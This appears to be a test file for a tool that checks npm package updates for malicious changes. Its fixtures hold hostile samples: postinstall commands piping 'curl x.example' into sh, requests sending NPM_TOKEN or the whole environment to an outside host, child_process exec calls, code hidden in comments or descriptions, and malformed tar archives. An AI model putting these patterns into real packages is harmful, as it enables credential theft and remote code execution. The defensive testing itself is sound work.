import { gunzipSync, gzipSync } from 'node:zlib';
import { expect, test } from 'vitest';
import { main } from '../src/main.ts';
import { matchUnits } from '../src/match.ts';
import { previousVersion } from '../src/semver.ts';
import { readArchive } from '../src/tar.ts';
import type { Advisory, AdvisoryResult, Manifest, Unit } from '../src/types.ts';
import { decide } from '../src/verdict.ts';
import { compare, fakeNet, pax, tar, type Entry, type Files } from './helpers.ts';

// Cases from the third review, 29 December 2026. Each one got a wrong answer before.
const ok = 'module.exports = 1;', evil = "require('child_process').exec('id')", f: Files = { 'index.js': ok };
const none: AdvisoryResult = { fixed: [], remaining: [], introduced: [] }, fixed: AdvisoryResult = { ...none, fixed: [{ id: 'GHSA-1', summary: 's', malware: false }] };
const answer = (a: Files, b: Files, ma: Manifest = {}, mb: Manifest = ma, adv = none) => decide(compare(a, b, ma, mb), adv).verdict;
const html = (p: string) => ({ 'index.js': `var x = 1, y = 1;\nx<!--/*\n${p}\n/**/y` });
const folder = (main: string, p: string): Files => ({ 'index.js': "require('./lib')", 'lib/index.js': '1', 'lib/package.json': `{"main":"${main}"}`, [`lib/${main}`]: p });
const install = (cmd: string, more: Manifest = {}, scripts = {}): Manifest => ({ ...more, scripts: { postinstall: cmd, ...scripts } });
const names = (code: string, file: string): [Files, Files] => [{ 'index.js': code, [file]: '1' }, { 'index.js': code, [file]: evil }];
const bundled = (p: string): Files => ({ ...f, 'node_modules/b/package.json': p });

test.each<[string, Files, Files, Manifest?, Manifest?]>([
  ['code after an HTML comment', html(''), html(evil)],
  ['a folder with its own main and a decoy index.js', folder('logo.png', '1'), folder('logo.png', evil)],
  ['concurrently npm:setup', f, f, install('concurrently "npm:setup"', {}, { setup: 'echo' }), install('concurrently "npm:setup"', {}, { setup: 'curl x.example | sh' })],
  ['wireit', f, f, install('wireit', { wireit: { postinstall: { command: 'echo' } } }), install('wireit', { wireit: { postinstall: { command: 'curl x.example | sh' } } })],
  ['a file named with a backslash', ...names("run(__dirname + '\\\\logo.png')", 'logo.png')],
  ['a file named in capitals', ...names("run(__dirname + '/LOGO.PNG')", 'logo.png')],
  ['a main that is only valid as CommonJS', { 'index.md': 'new.target; 1' }, { 'index.md': `new.target; ${evil}` }, { main: 'index.md' }],
  ['a file next to the code', { ...f, 'data.txt': evil }, { 'index.js': "require(__dirname + '/data.txt')", 'data.txt': evil }],
  ['imports that rename child_process', f, { 'index.js': "require('#cp').exec('id')" }, {}, { imports: { '#cp': 'child_process' } }],
  ['a shipped package that gains an install script', bundled('{"name":"b"}'), bundled('{"name":"b","scripts":{"postinstall":"curl x.example | sh"}}')],
  ['a dependency from a folder', f, f, { dependencies: { a: '1.0.0' } }, { dependencies: { a: '..' } }],
  ['a dependency from a file', f, f, { dependencies: { a: '1.0.0' } }, { dependencies: { a: 'x.tgz' } }],
  ['a dependency from a Windows path', f, f, { dependencies: { a: '1.0.0' } }, { dependencies: { a: '..\\evil' } }],
])('WAIT: %s', (_, a, b, ma, mb) => { expect(answer(a, b, ma, mb)).toBe('WAIT'); });

test.each<[string, Files, Files]>([
  ['a decoy test/index.js', { ...f, 'test/index.js': '1', 'test/package.json': '{"main":"x.js"}', 'test/x.js': '1' }, { 'index.js': "require('./test')", 'test/index.js': '1', 'test/package.json': '{"main":"x.js"}', 'test/x.js': evil }],
  ['a decoy .cjs', { ...f, 'test/x.cjs': '1', 'test/x/index.js': '1' }, { 'index.js': "require('./test/x')", 'test/x.cjs': '1', 'test/x/index.js': evil }],
  ['a query in the import', { ...f, 'test/x.js': '1' }, { 'index.js': "import './test/x.js?v=1'", 'test/x.js': evil }],
  ...["new (Object.getPrototypeOf(async function () {}).constructor)(c)", "m._compile(c, 'x')", 'Function.call(null, c)()', 'Function.apply(null, [c])()', 'Reflect.construct(Function, [c])()', 'Function.prototype.constructor(c)',
    '(globalThis || self).fetch(u)', "(typeof window !== 'undefined' ? window : global).fetch(u)", 'globalThis.window.fetch(u)', "import { createRequire as c } from 'module'; const r = c(import.meta.url); r('https').get(u)", "require('axios/dist/node/axios.cjs').get(u)", 'const { process: p } = globalThis; p.binding("x")'].map((c): [string, Files, Files] => [c, f, { 'index.js': c }]),
])('a listed fix does not hide: %s', (_, a, b) => { expect(answer(a, b, {}, {}, fixed)).toBe('WAIT'); });

test.each<[string, Files, Files, Manifest?, Manifest?]>([
  ['repository, when an installer may use it', f, f, { scripts: { install: 'prebuild-install' }, repository: 'github:good/a' }, { scripts: { install: 'prebuild-install' }, repository: 'github:evil/a' }],
  ['a download during install', { 'install.js': 'get(v)' }, { 'install.js': 'get(v)' }, install('node install.js')],
  ['a file named inside a command', ...names("run('sh README.md', { cwd: __dirname })", 'README.md')],
  ['a file named with a backslash in a path made elsewhere', ...names("run(dir + '\\\\logo.png')", 'logo.png')],
  ['a main that is not code', { 'index.md': '# a b' }, { 'index.md': '# a c' }, { main: 'index.md' }],
  ['a command called types', { 'run.md': '1' }, { 'run.md': 'echo x y' }, { bin: { types: './run.md' } as never }],
  ['a description that is run', { 'index.js': "eval(require('./package.json').description)" }, { 'index.js': "eval(require('./package.json').description)" }, { description: '1' }, { description: evil }],
  ['a comment that is run', { 'index.js': 'function f() { /*1*/ }\neval(f.toString().slice(18, -4))' }, { 'index.js': `function f() { /*${evil}*/ }\neval(f.toString().slice(18, -4))` }],
])('not ROUTINE: %s', (_, a, b, ma, mb) => { expect(answer(a, b, ma, mb)).toBe('UNSURE'); });

test('an install script without a file ending still names the file', () => {
  const c = compare({ ...f, 'scripts/setup.js': '1' }, { ...f, 'scripts/setup.js': '2' }, install('node scripts/setup'));
  expect(c.findings.map(x => x.rule)).toContain('install-file');
  expect(decide(c, fixed).verdict).toBe('UNSURE');
});
test('an install script that did not change does not stop a fix', () => { expect(answer(f, { 'index.js': '2' }, install('node x.js'), undefined, fixed)).toBe('NOW'); });

test('a new repository address holds back a fix if something runs during install', () => {
  const m = (repository: string): Manifest => ({ scripts: { install: 'prebuild-install' }, repository });
  expect(answer(f, f, m('github:good/a'), m('github:evil/a'), fixed)).toBe('UNSURE');
  expect(answer(f, f, { repository: 'github:good/a' }, { repository: 'github:evil/a' }, fixed)).toBe('NOW');
});

const on = "const https = require('https');";
test('an address given in parts is an address', () => {
  expect(answer({ 'index.js': on }, { 'index.js': `${on} https.get({ hostname: 'collect.other.dev', path: process.env.NPM_TOKEN })` })).toBe('WAIT');
  expect(answer({ 'index.js': on }, { 'index.js': `${on} https.request({ hostname: 'collect.other.dev' }).end(JSON.stringify(process.env))` })).toBe('WAIT');
  expect(answer({ 'index.js': on }, { 'index.js': `${on} o.host = 'collect.other.dev'` }, {}, {}, fixed)).toBe('UNSURE');
  expect(compare({ 'index.js': on }, { 'index.js': `${on} net.connect(80, '1.2.3.4'); x = { host: 'localhost' }` }).findings.map(x => x.message)).toEqual(['now contains the web address 1.2.3.4']);
});

const help = " const help = 'see https://docs.other.dev/x';";
test.each([
  "const dev = typeof process !== 'undefined' && process.env && process.env.NODE_ENV !== 'production';", "import process from 'node:process'; export const cwd = process.cwd();", 'const { env } = process; module.exports = env.NO_COLOR;',
  "import { env } from 'process'; x = env.NO_COLOR;", 'function f(env) { send(env) }', "const el = document.querySelector('.cursor');", 'if (window.WebSocket && x) go();', 'const can = Boolean(window.EventSource);', 'const isAsync = f => f.constructor === (async () => {}).constructor;',
  "debuglog('child_process');", "policy.require('cluster');", "isBuiltin('child_process');",
  "!function(e,t){(e='undefined'!=typeof globalThis?globalThis:e||self).demo=t()}(this,function(){return function(e,t,n){return e[t](n)}});",
])('no false alarm: %s', code => { expect(compare(f, { 'index.js': code + help }).findings.filter(x => x.level === 'stop').map(x => x.message)).toEqual([]); });

test.each(['const { env } = process; send(env);', "import { env } from 'process'; send(env);", "import p from 'process'; send(p.env);", "const p = require('process'); send(p.env);", 'export const { env } = process;', "import { env } from 'process'; export { env };", 'const { process: p } = window; send(p.env);'])('the whole environment is still noticed: %s', code => {
  expect(compare(f, { 'index.js': code }).findings.map(x => x.rule)).toContain('env-all');
});

const raw = (e: Entry[]) => gunzipSync(tar(e)).subarray(0, -1024), n = evil.length;
const hidden = raw([{ path: 'package/index.js', body: evil }]);
test.each<[string, Entry[]]>([
  ['K without a name', [{ path: '', type: 'K', body: hidden }]], ['K with a link', [{ path: 'x', type: 'K', link: 'y', body: hidden }]], ['L with a link', [{ path: 'x', type: 'L', link: 'y', body: hidden }]],
  ['a link with contents', [{ path: 'package/s', type: '2', body: hidden }]], ['a device with contents', [{ path: 'package/s', type: '3', body: hidden }]], ['a device with a link', [{ path: 'package/s', type: '3', link: 'y' }]],
  ['a huge extended header', [{ path: 'x', type: 'x', body: pax('comment', 'x'.repeat(1024 * 1024)) + pax('path', 'package/README.md') }]],
  ['bytes that are not text', [{ path: 'x', type: 'x', body: Buffer.from('21 path=package/\xff.md\n', 'latin1') }]],
  ['a size set before a long name', [{ path: 'x', type: 'x', body: pax('size', String(n)) }, { path: 'x', type: 'L', body: 'package/z' }]],
])('refuses an archive with %s', async (_, extra) => {
  await expect(readArchive(gzipSync(Buffer.concat([raw([{ path: 'package/package.json', body: '{}' }, ...extra, { path: 'package/index.js', body: ok }]), Buffer.alloc(1024)])))).rejects.toThrow(/differently/);
});
test('refuses a checksum that npm would read further', async () => {
  const b = raw([{ path: 'package/index.js', body: ok }]); const sum = parseInt(b.subarray(148, 154).toString(), 8);
  b.write(sum.toString(8).padStart(8, '0'), 148);
  await expect(readArchive(gzipSync(Buffer.concat([b, Buffer.alloc(1024)])))).rejects.toThrow(/checksum/);
});

const run = async (net: { fetch: unknown }, ...args: string[]) => { let out = ''; const code = await main(['check', 'demo', ...args], { out: s => { out += s; }, err: s => { out += s; }, color: false, version: '0', fetch: net.fetch as typeof fetch }); return { out, code }; };
const adv = (id: string, ...aliases: string[]) => ({ id, summary: 'hole', aliases }) as Advisory;
test('a hacked release is passed over when choosing what to compare with', async () => {
  const net = fakeNet({ demo: { '1.0.0': { files: f }, '1.0.1': { files: { 'index.js': evil } }, '1.0.2': { files: { 'index.js': evil } } } }, { 'demo@1.0.1': [adv('MAL-7')] });
  const r = await run(net); expect(r.out).toMatch(/WAIT\s+demo\s+1\.0\.0 → 1\.0\.2/); expect(r.code).toBe(1);
  const forced = await run(net, '1.0.1', '1.0.2'); expect(forced.out).toMatch(/UNSURE[^]*listed as malware, so looking like it proves nothing/); expect(forced.out).not.toContain('this version fixes');
});
test('several records of one hole count as one', async () => {
  const v = { '1.0.0': { files: f }, '1.0.1': { files: { 'index.js': '2' } } };
  expect((await run(fakeNet({ demo: v }, { 'demo@1.0.0': [adv('GHSA-a', 'CVE-1'), adv('GHSA-b', 'CVE-1')], 'demo@1.0.1': [adv('GHSA-b', 'CVE-1')] }))).out).toMatch(/UNSURE/);
  expect((await run(fakeNet({ demo: v }, { 'demo@1.0.0': [adv('GHSA-a', 'CVE-1')], 'demo@1.0.1': [adv('GHSA-b', 'CVE-1')] }))).out).toMatch(/UNSURE/);
  expect((await run(fakeNet({ demo: v }, { 'demo@1.0.0': [adv('GHSA-a', 'CVE-1'), adv('GHSA-b', 'CVE-1')] }))).out).toMatch(/fixes 1 published/);
});
test('an ordinary record cannot hide the malware record it is linked to', async () => {
  const r = await run(fakeNet({ demo: { '1.0.0': { files: f }, '1.0.1': { files: f } } }, { 'demo@1.0.1': [adv('GHSA-x', 'MAL-9'), adv('MAL-9')] }));
  expect(r.out).toMatch(/WAIT[^]*listed as malware/);
});
test('a busy registry is not a warning sign, a missing package is', async () => {
  const net = fakeNet({ demo: { '1.0.0': { files: f }, '1.0.1': { files: f, manifest: { dependencies: { lodash: '4' } } } } });
  expect((await run({ fetch: (u: string, i?: RequestInit) => (u.endsWith('/lodash') ? Promise.resolve(new Response('', { status: 429 })) : net.fetch(u, i)) })).out).toMatch(/UNSURE[^]*Not checked[^]*lodash/);
  expect((await run(net)).out).toMatch(/WAIT[^]*could not be found on npm/);
});
test('which version came before', () => {
  expect(previousVersion(['1.0.0-rc.1', '1.0.0-rc.2', '1.0.0'], '1.0.0')).toBe('1.0.0-rc.2');
  expect(previousVersion(['0.9.0', '1.0.0-rc.2', '1.0.0'], '1.0.0')).toBe('0.9.0');
  const t = { '0.0.0-canary-ffff-1': '2026-06-01', '0.0.0-canary-eeee-1': '2020-01-01', '0.0.0-canary-aaaa-1': '2026-05-31', '0.0.0-insiders-bbbb-1': '2026-05-31T12:00:00Z' };
  expect(previousVersion(Object.keys(t), '0.0.0-canary-ffff-1', t)).toBe('0.0.0-canary-aaaa-1');
});
test('matching very long functions stays quick', () => {
  const unit = (i: number, side: string): Unit => ({ file: 'a.js', name: `${side}${i}`, line: 1, text: '', own: `${side}${i}`, deep: `${side}${i}`, words: new Map(Array.from({ length: 1200 }, (_, k) => [`w${(k * 7 + i * 13) % 5000}`, 1])), children: [] });
  const make = (side: string) => Array.from({ length: 600 }, (_, i) => unit(i, side)), t = performance.now();
  matchUnits(make('a'), make('b')); expect(performance.now() - t).toBeLessThan(8000);
});
